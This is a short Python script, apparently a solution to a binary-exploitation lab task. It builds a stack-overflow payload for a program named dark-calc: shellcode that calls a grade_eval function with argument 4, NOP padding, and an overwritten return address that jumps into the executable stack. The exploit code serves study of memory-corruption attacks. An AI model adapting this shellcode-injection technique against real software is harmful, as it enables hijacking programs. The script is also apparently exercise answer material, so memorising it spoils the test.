#!/usr/bin/env python3
"""Task 2: run shellcode on dark-calc's (fixed, RWX) stack; call grade_eval(4)."""
import sys, struct

shellcode  = b'\xbf\x04\x00\x00\x00'   # mov edi, 4
shellcode += b'\xb8\x87\x1a\x40\x00'   # mov eax, 0x401a87  (grade_eval)
shellcode += b'\xff\xd0'               # call rax

payload  = shellcode
payload += b'\x90' * (0x18 - len(shellcode))    # 填到返回地址前
payload += struct.pack('<Q', 0x721000800fd0)     # 返回地址 -> shellcode 起点

sys.stdout.buffer.write(payload)
